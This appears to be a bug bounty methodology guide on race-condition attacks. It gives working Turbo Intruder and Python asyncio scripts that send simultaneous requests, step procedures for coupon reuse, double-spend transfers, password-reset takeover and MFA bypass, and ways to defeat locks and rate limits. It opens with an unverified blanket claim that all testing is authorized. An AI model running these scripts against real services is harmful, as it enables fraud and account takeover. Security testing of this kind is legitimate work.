# Race Conditions — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **TOCTOU (Time of Check to Time of Use)** — Check permission then act with exploitable gap between
2. **Limit-Overrun** — Coupon reuse, vote manipulation, balance double-spend, invitation quota bypass
3. **Financial Operations** — Transfers, payments, withdrawals, currency conversion, refunds
4. **Account Operations** — Simultaneous email/password change, parallel MFA enrollment
5. **Invitation/Referral** — Redeem same invite link in parallel, referral bonus duplication
6. **File Upload + Processing** — Upload then access before validation/scan completes
7. **Session Races** — Parallel login/logout, session creation during revocation
8. **Email Verification** — Parallel verify requests, verify during email change
9. **Multi-Endpoint Races** — Two different API endpoints modifying the same resource
10. **Database Transaction Gaps** — Read-modify-write without proper isolation level
11. **State Machine Skips** — Parallel requests bypassing workflow state transitions
12. **Subscription/Trial** — Parallel free trial activations, subscription downgrades during billing

## Testing Methodology

### Step 1: Identify Race-Prone Operations
Priority targets (by bounty value):
- **Financial:** Transfers, payments, withdrawals, refunds, currency conversions
- **Redemption:** Coupons, vouchers, referral codes, invitation links, rewards points
- **Voting/Rating:** Likes, upvotes, reviews, poll votes
- **Account:** Email change, password reset, MFA toggle, role assignment
- **Resource Creation:** Duplicate account creation, duplicate order placement
- **Quota:** API rate limits, storage limits, free tier limits, seat limits

### Step 2: HTTP/2 Single-Packet Attack (Most Reliable)
The key technique — send 20-30 requests in a SINGLE TCP packet so they arrive simultaneously:

**How it works:**
- HTTP/2 multiplexes streams on one connection
- Withhold final DATA frames for all requests
- Release them all at once in one TCP packet
- Server processes them truly simultaneously (no network jitter)

**Turbo Intruder script (Burp):**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          engine=Engine.BURP2)  # HTTP/2 engine
    
    # Queue 20 identical requests
    for i in range(20):
        engine.queue(target.req, gate='race1')
    
    # Open gate — sends all requests in single packet
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

**Last-byte synchronization (HTTP/1.1 fallback):**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=30,
                          requestsPerConnection=1,
                          pipeline=False)
    
    for i in range(30):
        engine.queue(target.req, gate='race1')
    
    engine.openGate('race1')
```

### Step 3: Python asyncio Alternative
```python
import asyncio
import aiohttp

async def race_request(session, url, headers, data):
    async with session.post(url, headers=headers, data=data) as resp:
        return await resp.text(), resp.status

async def exploit_race(url, headers, data, count=30):
    async with aiohttp.ClientSession() as session:
        tasks = [race_request(session, url, headers, data) for _ in range(count)]
        results = await asyncio.gather(*tasks)
        return results

# Run
results = asyncio.run(exploit_race(
    "https://target.com/api/redeem",
    {"Cookie": "session=xxx", "Content-Type": "application/json"},
    '{"code": "COUPON50"}',
    count=30
))

# Check: how many succeeded vs expected (1)?
success_count = sum(1 for text, status in results if status == 200)
print(f"Redeemed {success_count} times (expected: 1)")
```

### Step 4: Test Specific Race Patterns

**Limit-overrun (double spend):**
```
1. Set up account with $100 balance
2. Send 20 simultaneous transfer requests for $100 each
3. Check: did more than $100 get transferred?
4. Also check: negative balance? Overdraft?
```

**Coupon/voucher reuse:**
```
1. Obtain single-use coupon code
2. Send 20 simultaneous redemption requests with same code
3. Check: was coupon applied multiple times?
4. Measure: how many times was the discount applied?
```

**Vote/like manipulation:**
```
1. Send 20 simultaneous like/upvote requests
2. Check: did count increase by more than 1?
3. Try with both authenticated (same user) and mixed users
```

**Parallel account creation (email uniqueness bypass):**
```
1. Send 20 simultaneous signup requests with same email
2. Check: were multiple accounts created?
3. Can you log into more than one?
```

**Password reset race:**
```
1. Request password reset for victim
2. Simultaneously: change victim's email to attacker-controlled
3. Check: does reset token get sent to attacker's new email?
```

**MFA enrollment race:**
```
1. Begin MFA enrollment flow
2. Simultaneously: send request to disable MFA requirement
3. Check: was MFA both enrolled and bypassed?
```

**Invitation acceptance race:**
```
1. Get invitation link (single-use)
2. Send 20 simultaneous acceptance requests from different accounts
3. Check: did multiple accounts gain access?
```

### Step 5: Multi-Endpoint Races

Some races involve TWO DIFFERENT endpoints hitting the same resource:

**Example — balance transfer race:**
```
Endpoint A: POST /api/transfer (debit from account)
Endpoint B: POST /api/withdraw (also debit from account)

Race: Send transfer AND withdraw simultaneously
Both read balance=$100, both proceed, $200 total debited from $100 balance
```

**Example — permission + action race:**
```
Endpoint A: DELETE /api/user/123/permission (revoke access)
Endpoint B: GET /api/admin/secrets (requires permission)

Race: Permission check passes for B before A completes revocation
```

### Step 6: Database Transaction Exploitation

**Read-committed isolation (most common, most vulnerable):**
```
Transaction A: SELECT balance WHERE user=1  → $100
Transaction B: SELECT balance WHERE user=1  → $100
Transaction A: UPDATE balance SET balance = balance - 100  → $0
Transaction B: UPDATE balance SET balance = balance - 100  → $-100 (or $0 if CHECK constraint)
Transaction A: COMMIT
Transaction B: COMMIT
```

**Testing approach:**
- Look for read-modify-write patterns (check value, modify value, save)
- Financial operations are highest value targets
- Atomic operations (UPDATE ... SET x = x - 1 WHERE x > 0) are NOT vulnerable
- SELECT then UPDATE in application code IS vulnerable

### Step 7: Confirm and Measure Impact

**Evidence collection:**
- Capture all 20+ responses with timestamps
- Show before/after state (balance, count, permissions)
- Calculate financial impact: "Exploited 5 of 20 attempts = $500 stolen from $100 balance"
- Note: some races are probabilistic — run multiple batches

**State verification:**
```
Before: Balance = $100, Coupon unused, Votes = 0
Attack: 20 parallel requests
After:  Balance = -$400 (5 succeeded), Coupon used 3x, Votes = 7
```

### Step 8: Escalation Chains

**Race → Financial fraud:**
- Double-spend on payment: transfer $100 to two different recipients simultaneously
- Refund race: request refund while purchase is processing → get product AND money back
- Currency conversion race: convert during rate change, exploit rounding

**Race → Privilege escalation:**
- Race to accept admin invitation before it's revoked
- Race between role downgrade and privileged action
- Race to create first admin account during setup

**Race → Data integrity:**
- Parallel writes causing inconsistent state
- Race in cascading delete operations
- Race between backup and modification

## Advanced Techniques

### Session Puzzling via Race
```
1. Start password reset flow (session gets "reset" state)
2. Simultaneously access admin panel (session checked for "admin" state)
3. Race: session state partially written → inconsistent access
```

### File System Races
```
1. Upload file → server saves to temp location
2. Race: access file at temp location before validation moves/deletes it
3. Useful when: antivirus scan, image validation, extension check happens after save
```

### Cache Races
```
1. User A loads sensitive page → response cached
2. User B requests same page → gets User A's cached response
3. Race: send request during cache invalidation window
```

### Rate Limit Bypass via Race
```
1. Rate limit: 5 requests per minute
2. Send 50 requests in single packet
3. If rate limiter is async/eventually consistent: all 50 may pass initial check
```

## Bypass Techniques

**Server-side locking bypass:**
- Try different connection pools (HTTP/1.1 vs HTTP/2)
- Try from different source IPs (if available)
- Try with slightly different parameters (same effective action)
- Try multi-endpoint races (lock on endpoint A doesn't block endpoint B)

**Idempotency key bypass:**
- Omit the idempotency key
- Use different keys for identical operations
- Test if idempotency check is per-connection or global

**Retry-after bypass:**
- Server returns 429 with retry-after
- Race condition: send burst before 429 processing kicks in

## Tools
- **Turbo Intruder** — Burp extension, HTTP/2 single-packet attack
- **Race The Web** — Go tool for testing race conditions
- **Custom Python asyncio** — Full control over timing
- **GNU parallel** — Quick CLI-based parallel curl requests
- **h2load** — HTTP/2 benchmarking tool with precise timing

## References
- 16 race condition writeups catalogued — highest avg bounty ($1,424) of all categories
- $15,250 race condition (top bounty in category)
- Double Payout via PayPal ($10,000 — Coinbase)
- SteamGuard bruteforce via race ($2,500 — Valve)
- Gas reporting bond manipulation ($5,000 — Augur)
- James Kettle "Smashing the state machine" (PortSwigger Research)
- HTTP/2 single-packet attack technique (PortSwigger)
